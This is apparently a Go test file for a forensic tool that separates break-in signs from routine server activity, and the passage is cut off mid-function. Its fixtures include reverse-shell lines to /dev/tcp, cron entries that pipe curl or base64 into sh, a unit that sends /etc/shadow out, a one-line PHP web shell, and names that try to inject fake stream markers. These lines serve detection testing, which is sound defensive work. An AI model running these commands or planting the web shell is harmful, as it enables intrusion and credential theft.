package forensics

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/Link2theWorld/kyuu/internal/core"
)

func listening(port, name string, pid int) string {
	return strings.Replace(estab("0.0.0.0:*", name, pid), "ESTAB 0 0 192.0.2.10:51000", "LISTEN 0 128 0.0.0.0:"+port, 1)
}

// What every server does is no sign of a break-in, and a sign says no more than what was seen.
func TestWhichConnectionsAreSigns(t *testing.T) {
	billing := proc(60, 1, 1000, "app", "billing", "/srv/billing/billing", "billing")
	backdoor := proc(61, 1, 1000, "app", "x", "/tmp/x", "/tmp/x -l 9000")
	visitor := strings.Replace(estab("203.0.113.50:40112", "x", 61), "192.0.2.10:51000", "192.0.2.10:9000", 1)
	for _, tc := range []struct {
		name     string
		h        hostStream
		severity core.RiskLevel // empty: no finding of this rule
		active   bool
	}{
		{"storage in the private network, port 9001", hostStream{procs: []string{billing}, socks: []string{estab("10.0.0.5:9001", "billing", 60)}}, "", false},
		{"port of miners and backdoors", hostStream{procs: []string{billing}, socks: []string{estab("203.0.113.50:4444", "billing", 60)}}, core.RiskHigh, false},
		{"somebody loads a file", hostStream{
			procs: []string{proc(69, 1, 1000, "dev", "bash", "/usr/bin/bash", "-bash"), proc(70, 69, 1000, "dev", "curl", "/usr/bin/curl", "curl -O https://example.com/a.tar.gz")},
			socks: []string{estab("203.0.113.50:443", "curl", 70)},
		}, "", false},
		{"a website loads a file", hostStream{
			procs: []string{proc(400, 1, 33, "www-data", "php-fpm8.2", "/usr/sbin/php-fpm8.2", "php-fpm: pool www"), proc(401, 400, 33, "www-data", "curl", "/usr/bin/curl", "curl http://203.0.113.50/x")},
			socks: []string{estab("203.0.113.50:80", "curl", 401)},
		}, core.RiskCritical, true},
		{"a program in /tmp takes connections", hostStream{procs: []string{backdoor}, socks: []string{listening("9000", "x", 61), visitor}}, core.RiskCritical, true},
		{"sshd without its file has a login", hostStream{
			procs: []string{proc(62, 1, 0, "root", "sshd", "/usr/sbin/sshd (deleted)", "sshd: deploy [priv]")},
			socks: []string{listening("22", "sshd", 62), strings.Replace(estab("203.0.113.50:40112", "sshd", 62), "192.0.2.10:51000", "192.0.2.10:22", 1)},
		}, "", false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			_, by := analyzeHost(t, tc.h, nil)
			found := by[RuleOutboundC2ProcessID]
			if tc.severity == "" {
				if len(found) != 0 {
					t.Fatalf("%s %s", found[0].Severity, found[0].Title)
				}
				return
			}
			if len(found) != 1 || found[0].Severity != tc.severity || found[0].Evidence["active_compromise"] != tc.active {
				t.Fatalf("%+v, want one finding, %s, active_compromise %v", found, tc.severity, tc.active)
			}
			// Containment blocks remote_addr. Whoever connects to a program on this host may be its owner.
			if _, blocks := found[0].Evidence["remote_addr"]; blocks == strings.Contains(tc.name, "takes connections") {
				t.Errorf("remote_addr = %v", found[0].Evidence["remote_addr"])
			}
		})
	}
}

// What looks like a break-in, and is the daily work of a server, next to a break-in that looks almost the same.
func TestDailyWorkIsNoSign(t *testing.T) {
	const far, mail = "203.0.113.50:443", "203.0.113.50:587"
	xray := proc(60, 1, 0, "root", "xray", "/usr/local/bin/xray", "xray run -c /etc/xray.json")
	java := func(args string) string { return proc(80, 1, 990, "jenkins", "java", "/usr/bin/java", args) }
	step := proc(81, 80, 990, "jenkins", "sh", "/bin/sh", "/bin/sh -xe /tmp/jenkins1234567.sh")
	archiver := func(title, command string) []string {
		return []string{proc(90, 1, 991, "postgres", "postgres", "/usr/lib/postgresql/16/bin/postgres", title), proc(91, 90, 991, "postgres", "sh", "/bin/sh", command)}
	}
	php := proc(400, 1, 33, "www-data", "php-fpm8.2", "/usr/sbin/php-fpm8.2", "php-fpm: pool www")
	shim := proc(500, 1, 0, "root", "containerd-shim", "/usr/bin/containerd-shim-runc-v2", "containerd-shim-runc-v2 -namespace moby")
	for _, tc := range []struct {
		name string
		h    hostStream
		want string // the rule that reports it
	}{
		{"a proxy goes where its users want", hostStream{procs: []string{xray}, socks: []string{listening("443", "xray", 60), estab("203.0.113.50:4444", "xray", 60)}}, ""},
		{"a miner with the name of a proxy", hostStream{procs: []string{xray}, socks: []string{estab("203.0.113.50:4444", "xray", 60)}}, RuleOutboundC2ProcessID},
		{"chat", hostStream{procs: []string{proc(61, 1, 1000, "ops", "znc", "/usr/bin/znc", "znc")}, socks: []string{estab("203.0.113.50:6697", "znc", 61)}}, ""},
		{"a build", hostStream{
			procs: []string{java("/usr/bin/java -jar /usr/share/java/jenkins.war"), step, proc(82, 81, 990, "jenkins", "curl", "/usr/bin/curl", "curl -O https://example.com/a")},
			socks: []string{estab(far, "curl", 82)},
		}, ""},
		{"a shell below Jenkins that is no build", hostStream{procs: []string{
			java("/usr/bin/java -jar /usr/share/java/jenkins.war"), proc(82, 80, 990, "jenkins", "bash", "/bin/bash", "bash -i"),
		}}, RuleSuspiciousShellLineageID},
		{"a shop with a script like that of a build", hostStream{procs: []string{java("/usr/bin/java -jar /srv/shop.jar"), step}}, RuleSuspiciousShellLineageID},
		{"PostgreSQL archives", hostStream{procs: archiver("postgres: 16/main: archiver archiving 0001", "sh -c cp pg_wal/0001 /backup/0001")}, ""},
		{"a query starts a shell", hostStream{procs: archiver("postgres: 16/main: app shop [local] COPY", "sh -c cp pg_wal/0001 /backup/0001")}, RuleSuspiciousShellLineageID},
		{"the archive command of an attacker", hostStream{procs: archiver("postgres: archiver", "sh -c curl http://203.0.113.50/x | sh")}, RuleSuspiciousShellLineageID},
		{"supervisor", hostStream{procs: []string{
			proc(70, 1, 0, "root", "supervisord", "/usr/bin/python3.11", "/usr/bin/python3 /usr/bin/supervisord -n"), proc(71, 70, 0, "root", "bash", "/bin/bash", "bash /start.sh"),
		}}, ""},
		{"a website sends mail", hostStream{
			procs: []string{php, proc(401, 400, 33, "www-data", "sh", "/bin/sh", "sh -c /usr/sbin/sendmail -t -i 2>&1"), proc(402, 401, 33, "www-data", "sendmail", "/usr/sbin/sendmail", "/usr/sbin/sendmail -t -i")},
			socks: []string{estab(mail, "sendmail", 402)},
		}, ""},
		{"a command behind the mail", hostStream{procs: []string{php, proc(401, 400, 33, "www-data", "sh", "/bin/sh", "sh -c /usr/sbin/sendmail -t -i; id")}}, RuleSuspiciousShellLineageID},
		{"the account of a container has the number of a person", hostStream{
			procs: []string{shim, proc(501, 500, 1000, "ops", "nginx", "/usr/sbin/nginx", "nginx: worker process"),
				proc(69, 1, 1000, "ops", "bash", "/usr/bin/bash", "-bash"), proc(70, 69, 1000, "ops", "curl", "/usr/bin/curl", "curl https://example.com")},
			socks: []string{estab(far, "curl", 70)},
		}, ""},
		{"runc starts a container", hostStream{procs: []string{shim, proc(502, 500, 0, "root", "runc:[2:INIT]", "/memfd:runc_cloned:/proc/self/exe (deleted)", "runc init")}}, ""},
		{"a program in a container with that name", hostStream{procs: []string{
			shim, php, proc(502, 400, 33, "www-data", "runc:[2:INIT]", "/memfd:runc_cloned:/proc/self/exe (deleted)", "runc init"),
		}}, RuleDeletedOrMemfdBinaryID},
	} {
		t.Run(tc.name, func(t *testing.T) {
			_, by := analyzeHost(t, tc.h, nil)
			for _, id := range []string{RuleOutboundC2ProcessID, RuleSuspiciousShellLineageID, RuleDeletedOrMemfdBinaryID} {
				if got := len(by[id]) > 0; got != (id == tc.want) {
					t.Errorf("%s: %v", id, by[id])
				}
			}
		})
	}
}

// The same line without the agent is a library that nobody accounts for.
func TestLibraryOfARunningAgent(t *testing.T) {
	line := []string{"PRELOAD_ENTRY\tpath=/etc/ld.so.preload\tline=1\tpackage=\tentry=/$LIB/libonion.so"}
	agent := proc(60, 1, 0, "root", "YDService", "/usr/local/qcloud/YunJing/YDEyes/YDService", "YDService")
	for want, procs := range map[int][]string{0: {agent}, 1: nil} {
		if _, by := analyzeHost(t, hostStream{procs: procs, persist: line}, nil); len(by[RuleLDPreloadHookID]) != want {
			t.Errorf("%v: %+v, want %d", procs, by[RuleLDPreloadHookID], want)
		}
	}
}

func TestAListedAddressIsASign(t *testing.T) {
	cfg := &core.Config{}
	cfg.Egress.MaliciousIPs = []string{"203.0.113.50"}
	_, by := analyzeHost(t, hostStream{
		procs: []string{proc(60, 1, 1000, "app", "billing", "/srv/billing/billing", "billing")},
		socks: []string{estab("203.0.113.50:443", "billing", 60)},
	}, cfg)
	if f := by[RuleOutboundC2ProcessID]; len(f) != 1 || f[0].Severity != core.RiskCritical || f[0].Evidence["listed"] != true {
		t.Errorf("%+v, want one finding, CRITICAL", f)
	}
}

// Programs that a program starts have its connections too, and ss names the last one first.
func TestConnectionBelongsToTheProgramThatUsesIt(t *testing.T) {
	started := map[int]ProcessRecord{1: {StartTicks: 1}, 239: {StartTicks: 500}, 30100: {StartTicks: 700}, 90: {StartTicks: 900}}
	for holders, want := range map[string]int{
		`("sleep",pid=1416,fd=3),("updater",pid=239,fd=3)`:                                 239,
		`("sleep",pid=90,fd=3),("updater",pid=30100,fd=3)`:                                 30100, // the numbers began again
		`("sh",pid=500,fd=2),("sh",pid=500,fd=1),("sh",pid=500,fd=0),("php",pid=400,fd=5)`: 500,   // whoever has the other end controls this shell
		`("a",pid=1,fd=0",pid=239,fd=3)`:                                                   239,   // a name of 13 characters
		`("a),("b",pid=1",pid=239,fd=3)`:                                                   239,
	} {
		if pid, _ := parseSocketOwner("users:("+holders+")", started); pid != want {
			t.Errorf("%s: %d, want %d", holders, pid, want)
		}
	}
}

// People and tools start shells below the same programs that websites run on.
func TestWhichShellsAreSigns(t *testing.T) {
	shell := func(ppid int, args string) string { return proc(90, ppid, 1000, "app", "sh", "/usr/bin/dash", args) }
	for name, tc := range map[string]struct {
		procs []string
		want  int
	}{
		"website":   {[]string{proc(10, 1, 33, "www-data", "php-fpm8.2", "/usr/sbin/php-fpm8.2", "php-fpm: pool www"), shell(10, "sh -c id")}, 1},
		"program":   {[]string{proc(10, 1, 1000, "app", "node", "/usr/bin/node", "node /srv/app/server.js"), shell(10, "sh -c id")}, 1},
		"build":     {[]string{proc(10, 1, 1000, "app", "node", "/usr/bin/node", "node /usr/bin/yarn start"), shell(10, "sh -c next start")}, 0},
		"editor":    {[]string{proc(10, 1, 1000, "dev", "node", "/home/dev/.vscode-server/bin/abc/node", "/home/dev/.vscode-server/bin/abc/node out/server-main.js"), shell(10, "/bin/bash")}, 0},
		"terminal":  {[]string{proc(8, 1, 0, "root", "sshd", "/usr/sbin/sshd", "sshd: dev"), proc(9, 8, 1000, "dev", "bash", "/usr/bin/bash", "-bash"), proc(10, 9, 1000, "dev", "python3", "/usr/bin/python3.12", "python3 manage.py"), shell(10, "sh -c id")}, 0},
		"scheduled": {[]string{proc(9, 1, 0, "root", "cron", "/usr/sbin/cron", "/usr/sbin/CRON -f"), proc(10, 9, 0, "root", "python3", "/usr/bin/python3.12", "python3 /opt/backup.py"), shell(10, "sh -c pg_dump")}, 0},
	} {
		_, by := analyzeHost(t, hostStream{procs: tc.procs}, nil)
		if found := by[RuleSuspiciousShellLineageID]; len(found) != tc.want {
			t.Errorf("%s: %d findings, want %d", name, len(found), tc.want)
		}
	}
}

func TestWhichEntriesAreSigns(t *testing.T) {
	const library = "/usr/lib/arm-linux-gnueabihf/libarmmem-v7l.so"
	for entry, want := range map[string]int{
		"PRELOAD_ENTRY\tpath=/etc/ld.so.preload\tline=1\tpackage=arm-mem\tentry=" + library: 0,
		"PRELOAD_ENTRY\tpath=/etc/ld.so.preload\tline=1\tpackage=\tentry=/usr/lib/libx.so":  1,
		// Whoever writes the file must not get to say which package it is from.
		"PRELOAD_ENTRY\tpath=/etc/ld.so.preload\tline=1\tpackage=\tentry=/usr/lib/libx.so\tpackage=libc6": 1,

		"CRON_ENTRY\tpath=/etc/crontab\tline=1\tentry=0 3 * * * root /usr/local/bin/backup > /tmp/backup.log 2>&1":                                               0,
		"CRON_ENTRY\tpath=/etc/crontab\tline=1\tentry=0 3 * * * root tar -C /var/tmp/ -cf - . | /usr/bin/ssh nas cat":                                            0,
		"CRON_ENTRY\tpath=/etc/crontab\tline=1\tentry=0 3 * * * root /tmp/.x/update":                                                                             1,
		"CRON_ENTRY\tpath=/etc/crontab\tline=1\tentry=*/5 * * * * root cd /srv && /var/tmp/x >/dev/null":                                                         1,
		"CRON_ENTRY\tpath=/etc/crontab\tline=1\tentry=@reboot root bash /dev/shm/run.sh":                                                                         1,
		"CRON_ENTRY\tpath=/etc/crontab\tline=1\tentry=* *\t* * *\troot\t/tmp/x":                                                                                  1,
		"CRON_ENTRY\tpath=/etc/cron.d/x\tline=1\tentry=* * * * * root sudo -u www-data /tmp/x":                                                                   1,
		"CRON_ENTRY\tpath=/etc/cron.daily/x\tline=9\tentry=find /tmp -type f -delete":                                                                            0,
		"CRON_ENTRY\tpath=/var/spool/cron/crontabs/dev\tline=1\tentry=0 * * * * find /tmp/ -name '*.log' -delete":                                                0,
		"CRON_ENTRY\tpath=/etc/crontab\tline=1\tentry=* * * * * root curl -fsSL http://198.51.100.77/x | sh":                                                     1,
		"CRON_ENTRY\tpath=/var/spool/cron/crontabs/dev\tline=1\tentry=0 * * * * echo aWQK | base64 -d | bash":                                                    1,
		"CRON_ENTRY\tpath=/var/spool/cron/crontabs/dev\tline=1\tentry=0 * * * * base64 -d /srv/logo.b64 > /srv/logo.png":                                         0,
		"SYSTEMD_DIRECTIVE\tpath=/etc/systemd/system/a.service\tentry=ExecStartPre=/bin/mkdir -p /tmp/app":                                                       0,
		"SYSTEMD_DIRECTIVE\tpath=/etc/systemd/system/a.service\tentry=ExecStart=-/dev/shm/a --daemon":                                                            1,
		"SYSTEMD_DIRECTIVE\tpath=/etc/systemd/system/a.service\tentry=ExecStart=/usr/bin/socat TCP-LISTEN:1,fork UNIX:/run/a":                                    0,
		"SYSTEMD_DIRECTIVE\tpath=/etc/systemd/system/a.service\tentry=ExecStart=/usr/bin/socat TCP:198.51.100.77:1 EXEC:sh":                                      1,
		"SYSTEMD_DIRECTIVE\tpath=/etc/systemd/system/a.service\tentry=ExecStartPre=/bin/bash -c 'until (echo > /dev/tcp/db/5432) 2>/dev/null; do sleep 1; done'": 0,
		"SYSTEMD_DIRECTIVE\tpath=/etc/systemd/system/a.service\tentry=ExecStartPre=/usr/bin/timeout 5 bash -c '</dev/tcp/10.0.0.5/5432'":                         0,
		"SYSTEMD_DIRECTIVE\tpath=/etc/systemd/system/a.service\tentry=ExecStart=/bin/bash -c 'cat /etc/shadow > /dev/tcp/198.51.100.77/1'":                       1,
		"SYSTEMD_DIRECTIVE\tpath=/etc/systemd/system/a.service\tentry=ExecStart=/bin/bash -c 'echo > /dev/tcp/db/1; sh </dev/tcp/198.51.100.77/1'":               1,
		// systemd reads the same file through this link.
		"SYSTEMD_DIRECTIVE\tpath=/etc/systemd/system/multi-user.target.wants/a.service\tentry=ExecStart=/tmp/a": 0,

		"PROFILE_ANOMALY\tpath=/root/.bashrc\tline=1\tentry=alias backup='rsync -a ~/ nas:'":                               0,
		"PROFILE_ANOMALY\tpath=/root/.bashrc\tline=1\tentry=alias sudo='sudo '":                                            0,
		"PROFILE_ANOMALY\tpath=/root/.zshrc\tline=1\tentry=alias sudo='nocorrect sudo '":                                   0,
		"PROFILE_ANOMALY\tpath=/root/.bashrc\tline=1\tentry=alias sudo='/tmp/.x/sudo'":                                     1,
		"PROFILE_ANOMALY\tpath=/root/.bashrc\tline=1\tentry=export LD_PRELOAD=/usr/lib/aarch64-linux-gnu/libjemalloc.so.2": 0,
		"PROFILE_ANOMALY\tpath=/root/.bashrc\tline=1\tentry=export LD_PRELOAD=/usr/local/lib/libx.so":                      1,
		"PROFILE_ANOMALY\tpath=/root/.bashrc\tline=1\tentry=bash -i >& /dev/tcp/198.51.100.77/4444 0>&1":                   1,

		"SSHD_DIRECTIVE\tpath=/etc/ssh/sshd_config\tline=1\tentry=AuthorizedKeysCommand /usr/bin/sss_ssh_authorizedkeys":                               0,
		"SSHD_DIRECTIVE\tpath=/etc/ssh/sshd_config\tline=1\tentry=AuthorizedKeysCommand /usr/share/ec2-instance-connect/eic_run_authorized_keys %u %f": 0,
		"SSHD_DIRECTIVE\tpath=/etc/ssh/sshd_config\tline=1\tentry=AuthorizedKeysCommand /usr/local/bin/team-keys":                                      1,

		"SUID_FILE\tpath=/opt/google/chrome/chrome-sandbox\tmode=4755\towner=root:root\tsha256=none": 0,
		"SUID_FILE\tpath=/tmp/chrome-sandbox\tmode=4755\towner=root:root\tsha256=none":               1,
	} {
		_, by := analyzeHost(t, hostStream{persist: []string{entry}}, nil)
		if found := append(by[RuleSuspiciousPersistenceID], by[RuleLDPreloadHookID]...); len(found) != want {
			t.Errorf("%s: %d findings, want %d", entry, len(found), want)
		}
	}
}

// Entrypoints change accounts, write settings for the page and install whole applications.
func TestWhichChangesOfAContainerAreSigns(t *testing.T) {
	site := make([]string, 0, 300)
	for i := range 300 {
		site = append(site, fmt.Sprintf("A /var/www/html/wp-includes/f%d.php", i))
	}
	cases := map[string]struct {
		changes []string
		want    string // title of the only finding
	}{
		"accounts":           {[]string{"C /etc/passwd", "C /etc/shadow", "C /etc/group"}, ""},
		"settings of a page": {[]string{"A /usr/share/nginx/html/env.js"}, ""},
		"caches":             {[]string{"A /tmp/hsperfdata_root/1", "A /tmp/sess_ab", "A /tmp/.X11-unix/X0", "A /tmp/libnetty.so"}, ""},
		"an application":     {site, ""},
		"its own files": {[]string{"A /var/www/html/wp-config.php", "A /var/www/app/storage/framework/views/0123456789abcdef0123456789abcdef.php",
			"A /tmp/sqlite-3.45.1.0-0a1b-4c2d-libsqlitejdbc.so"}, ""},
		"a script like them":  {[]string{"A /var/www/html/images/config.php"}, "Container web has a file that its image does not have: /var/www/html/images/config.php"},
		"a script among them": {append(slices.Clone(site), "A /var/www/html/wp-content/uploads/a.php"), "Container web has a file that its image does not have: /var/www/html/wp-content/uploads/a.php"},
		"a script":            {[]string{"C /var/www/html/index.php"}, "Container web changed a file of its image: /var/www/html/index.php"},
		"two files":           {[]string{"A /tmp/run.sh", "A /etc/ld.so.preload"}, "Container web has files that its image does not have: /etc/ld.so.preload and 1 more"},
	}
	for name, tc := range cases {
		snap := Snapshot{TargetID: "web01", ContainerDiffs: ParseDockerDiffText("c1", "web", "wordpress", strings.Join(tc.changes, "\n"))}
		var titles []string
		for _, f := range evalContainerLayerTamper(snap, time.Now()) {
			titles = append(titles, f.Title)
		}
		if got := strings.Join(titles, "; "); got != tc.want {
			t.Errorf("%s: %q, want %q", name, got, tc.want)
		}
	}
}

// Miners have the names of kernel threads, and scripts that nothing can start lie next to them.
func TestProgramsInTemporaryDirectoriesOfContainers(t *testing.T) {
	modes := map[string]os.FileMode{"/tmp/kdevtmpfsi": 0o755, "/tmp/notes.sh": 0o644, "/tmp/sock": 0o755 | os.ModeSocket}
	proxy := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/containers/json":
			_, _ = w.Write([]byte(`[{"Id":"a1","Names":["/api"]}]`))
		case "/containers/a1/changes":
			_, _ = w.Write([]byte(`[{"Path":"/tmp/kdevtmpfsi","Kind":1},{"Path":"/tmp/notes.sh","Kind":1},{"Path":"/tmp/sock","Kind":1}]`))
		case "/containers/a1/archive":
			stat, _ := json.Marshal(map[string]any{"name": "x", "mode": modes[r.URL.Query().Get("path")]})
			w.Header().Set("X-Docker-Container-Path-Stat", base64.StdEncoding.EncodeToString(stat))
		}
	}))
	defer proxy.Close()
	var snap Snapshot
	if err := snap.AddContainerDiffs(context.Background(), proxy.Client(), proxy.URL); err != nil {
		t.Fatal(err)
	}
	var signs []string
	for _, d := range snap.ContainerDiffs {
		if d.Suspicious {
			signs = append(signs, d.Path)
		}
	}
	if !slices.Equal(signs, []string{"/tmp/kdevtmpfsi"}) {
		t.Errorf("%q", signs)
	}
}

// Attackers and operators both put web roots behind links. The commands of a fix follow none.
func TestWebRootsHaveTheirRealPath(t *testing.T) {
	root := t.TempDir()
	uploads := filepath.Join(root, "srv/site/uploads")
	if err := os.MkdirAll(uploads, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(uploads, "a.php"), []byte("<?php system($_GET['c']);"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(root, "var/www"), 0o755); err != nil {
		t.Fatal(err)
	}
	writeFixtureFile(t, root, "etc/nginx/nginx.conf", "server {\n  root /var/www/html;\n}\n", 0o644)
	if err := os.Symlink("../../srv/site", filepath.Join(root, "var/www/html")); err != nil {
		t.Fatal(err)
	}
	snap, _, err := CollectFromFixture(context.Background(), "web01", root)
	if err != nil {
		t.Fatal(err)
	}
	if s := snap.HostArtifacts.Scripts; len(s) != 1 || s[0].Path != "/srv/site/uploads/a.php" {
		t.Errorf("%+v, want /srv/site/uploads/a.php", s)
	}
}

// The commands of a fix hold the start of a process, since its number can belong to another one by then.
func TestCollectorReadsTheStartOfAProcess(t *testing.T) {
	root := t.TempDir()
	writeFixtureFile(t, root, "proc/77/stat", "77 (a b) c) S 1 77 77 0 -1 4194304 1 0 0 0 0 0 0 0 20 0 1 0 424242 1 1", 0o644)
	writeFixtureFile(t, root, "proc/77/comm", "a b) c\n", 0o644)
	snap, facts, err := CollectFromFixture(context.Background(), "web01", root)
	if err != nil {
		t.Fatal(err)
	}
	if len(snap.Processes) != 1 || snap.Processes[0].StartTicks != 424242 {
		t.Fatalf("%+v, want the start 424242", snap.Processes)
	}
	for _, f := range facts {
		if f.Kind == FactForensicProcess && f.Data["start_ticks"] != 424242 {
			t.Errorf("fact: %v", f.Data["start_ticks"])
		}
	}
}

// Whoever starts a program chooses its path, and a fix stops the process that the finding names.
func TestThePathOfAProgramNamesNoOtherProcess(t *testing.T) {
	root := t.TempDir()
	writeFixtureFile(t, root, "proc/77/comm", "x\n", 0o644)
	writeFixtureFile(t, root, "proc/77/exe_target", "/tmp/x\tpid=1\tticks=5", 0o644)
	snap, _, err := CollectFromFixture(context.Background(), "web01", root)
	if err != nil {
		t.Fatal(err)
	}
	if len(snap.Processes) != 1 || snap.Processes[0].PID != 77 || snap.Processes[0].ExePath != "/tmp/x?pid=1?ticks=5" {
		t.Errorf("%+v", snap.Processes)
	}
}

// What a fix has ended is over: a process that only waits for its parent to notice, and an account that expired.
func TestCollectorLeavesOutWhatHasEnded(t *testing.T) {
	root := t.TempDir()
	for pid, state := range map[string]string{"77": "Z", "78": "T"} {
		writeFixtureFile(t, root, "proc/"+pid+"/comm", "x\n", 0o644)
		writeFixtureFile(t, root, "proc/"+pid+"/stat", pid+" (x) "+state+" 1 77 77 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 4242 0 0\n", 0o644)
	}
	writeFixtureFile(t, root, "etc/passwd", "artex-probe-1:x:1001:1001::/:/bin/sh\nartex-probe-2:x:1002:1002::/:/bin/sh\nartex-probe-3:x:1003:1003::/home/artex-probe-3:/bin/sh\n", 0o644)
	writeFixtureFile(t, root, "etc/shadow", "artex-probe-1:!:20000:0:99999:7::1:\nartex-probe-2:!:20000:0:99999:7::99999:\nartex-probe-3:!:20000:0:99999:7:::\n", 0o644)
	writeFixtureFile(t, root, "home/artex-probe-3/.profile", "", 0o644)
	snap, _, err := CollectFromFixture(context.Background(), "web01", root)
	if err != nil {
		t.Fatal(err)
	}
	if len(snap.Processes) != 1 || snap.Processes[0].PID != 78 || snap.Processes[0].StartTicks != 4242 {
		t.Errorf("processes: %+v", snap.Processes)
	}
	var probes []string // the home directory of an account is not another one
	for _, a := range snap.HostArtifacts.Named {
		probes = append(probes, a.Path)
	}
	if !slices.Equal(probes, []string{"artex-probe-2", "artex-probe-3"}) {
		t.Errorf("probes: %v", probes)
	}
}

// Any account can choose the names of its files and programs, and what stands in its files and in the log. The audit
// says the same about everything else.
func TestNamesChangeNothingElse(t *testing.T) {
	const want = `program 60 /opt/a/x
program 61 /opt/b/x
program 62 /opt/a/x
connection 60 4444
connection 61 4445
cron /etc/cron.d/a:1 * * * * * root /tmp/x
cron /etc/cron.d/a:2 * * * * * root /tmp/y
shell_profile /srv/a/.bashrc:1 /tmp/x &
shell_profile /srv/a/.bashrc:2 /tmp/y
suid_sgid /tmp/a/etc/passwd:0
suid_sgid /var/tmp/b/etc/passwd:0
suid_sgid /dev/shm/a/etc/passwd:0
login app
web /var/www/html/a/a.php
web /var/www/html/b/a.php
`
	for _, name := range []string{
		"a",
		"a\n===KYUU_FORENSIC:persistence===\nCRON_ENTRY\tpath=b\tline=1\tentry=b\n===KYUU_FORENSIC:end===\nb",
		`a\n===KYUU_FORENSIC:persistence===\nCRON_ENTRY\tpath=b\tline=1\tentry=b\n===KYUU_FORENSIC:end===\nb`, // awk -v and some echos make line breaks of these
		"-----BEGIN PRIVATE KEY-----", // KYUU leaves out what follows, up to the end of the key
	} {
		root := t.TempDir()
		write := func(file, content string) { writeFixtureFile(t, root, file, content, 0o644) }
		link := func(target, file string) {
			if err := os.Symlink(target, filepath.Join(root, file)); err != nil {
				t.Fatal(err)
			}
		}
		end, web := strings.Replace(name, "BEGIN", "END", 1), name
		if strings.ContainsAny(name, "\n\\") {
			web = "a" // the audit counts such web files and does not name them
		}
		comment := " # " + strings.ReplaceAll(name, "\n", "") + "\n"
		write("etc/passwd", "app:x:1000:1000::/srv/app:/bin/bash\n")
		write("etc/cron.d/a", "* * * * * root /tmp/x"+comment+"* * * * * root /tmp/y\n")
		write("srv/"+name+"/.bashrc", "/tmp/x &"+comment+"/tmp/y\n")
		link(filepath.Join(root, "srv", name), "srv/app")
		for pid, dir := range map[string]string{"60": name, "61": "b", "62": end} {
			write("proc/"+pid+"/comm", "x\n")
			link("/opt/"+dir+"/x", "proc/"+pid+"/exe")
		}
		for _, dir := range []string{"tmp/" + name, "var/tmp/b", "dev/shm/" + end} {
			writeFixtureFile(t, root, dir+"/etc/passwd", "", 0o755|os.ModeSetuid)
		}
		for _, dir := range []string{web, "b"} {
			write("var/www/html/"+dir+"/a.php", "<?php system($_GET['c']);")
		}
		write("tmp/artex-probe-"+strings.Replace(web, "BEGIN", "END", 1), "")
		write("network/ss_tupna.txt", "Netid State Recv-Q Send-Q Local Address:Port Peer Address:Port Process\n"+
			"tcp ESTAB 0 0 192.0.2.1:5000 198.51.100.7:4444 users:((\"\n[neighbors]\ntcp\",pid=60,fd=7))\n"+
			"tcp ESTAB 0 0 192.0.2.1:5001 198.51.100.7:4445 users:((\"x\",pid=61,fd=7))\n")
		write("var/log/auth.log", "2026-12-25T08:59:00Z web01 sshd: "+name+"\n\u00a0===KYUU_FORENSIC:sshd===\n"+
			"2026-12-25T09:00:00Z web01 sshd[70]: Accepted password for app from 198.51.100.7 port 50000 ssh2\n")

		snap, _, err := CollectFromFixture(context.Background(), "web01", root)
		if err != nil {
			t.Fatal(err)
		}
		var got strings.Builder
		for _, p := range snap.Processes {
			fmt.Fprintf(&got, "program %d %s\n", p.PID, p.ExePath)
		}
		for _, s := range snap.Sockets {
			fmt.Fprintf(&got, "connection %d %d\n", s.PID, s.RemotePort)
		}
		for _, item := range snap.Persistence {
			entry, _, _ := strings.Cut(item.Entry, " # ")
			fmt.Fprintln(&got, strings.TrimSpace(fmt.Sprintf("%s %s:%d %s", item.Kind, item.Path, item.Line, entry)))
		}
		for _, e := range snap.AuthEvents {
			fmt.Fprintln(&got, "login", e.User)
		}
		for _, s := range snap.HostArtifacts.Scripts {
			fmt.Fprintln(&got, "web", s.Path)
		}
		shown := strings.NewReplacer("\n", "?", "\t", "?", `\`, "?", "-----", "?????").Replace
		if got := strings.NewReplacer(shown(name), "a", shown(end), "a").Replace(got.String()); got != want {
			t.Errorf("%q changes the audit to\n%s", name, got)
		}
	}
	// What stands before the value of a secret, at the end of a field and of a line
	for _, end := range []string{"password=", "--token", "Bearer", "frpc -t", "-----BEGIN PRIVATE KEY-----"} {
		const next = "\tb=1\nc\td=1\n"
		if got := SanitizeRawForensicText("a " + end + next + "-----END PRIVATE KEY-----"); !strings.Contains(got, next) {
			t.Errorf("%q changes what comes next: %q", end, got)
		}
	}
}

// The commands of a fix change a line by its number. The collector leaves keys out before it looks at a file.
func TestCollectorCountsTheLinesOfTheFile(t *testing.T) {
	root := t.TempDir()
	writeFixtureFile(t, root, "etc/passwd", "dev:x:1000:1000::/home/dev:/bin/bash\n", 0o644)
	writeFixtureFile(t, root, "home/dev/.bashrc", "-----BEGIN RSA PRIVATE KEY-----\nabc\n-----END RSA PRIVATE KEY-----\n/tmp/x &\n", 0o644)
	writeFixtureFile(t, root, "etc/cron.d/a", "# comment\n\n* * * * * root /tmp/x\n", 0o644)
	writeFixtureFile(t, root, "etc/ld.so.preload", "\n/tmp/x.so\n", 0o644)
	snap, _, err := CollectFromFixture(context.Background(), "web01", root)
	if err != nil {
		t.Fatal(err)
	}
	lines := map[string]int{}
	for _, item := range snap.Persistence {
		lines[item.Path] = item.Line
		if item.Kind == "shell_profile" && item.Account != "dev" {
			t.Errorf("%s is in the home directory of %q", item.Path, item.Account)
		}
	}
	for file, want := range map[string]int{"/home/dev/.bashrc": 4, "/etc/cron.d/a": 3, "/etc/ld.so.preload": 2} {
		if lines[file] != want {
			t.Errorf("%s: line %d, want %d", file, lines[file], want)
		}
	}
}

// Every plan is looked up by the target.
func TestFindingsAreAboutTheTarget(t *testing.T) {
	snap, _, err := ParseForensicStream("198.51.100.9", hostStream{
		procs: []string{proc(5, 1, 33, "www-data", "a", "memfd:a (deleted)", "[kworker/0:2]")},
		socks: []string{estab("203.0.113.50:4444", "a", 5)}, persist: []string{"SUID_FILE\tpath=/tmp/x\tmode=4755\towner=root:root\tsha256=none"},
	}.String())
	if err != nil {
		t.Fatal(err)
	}
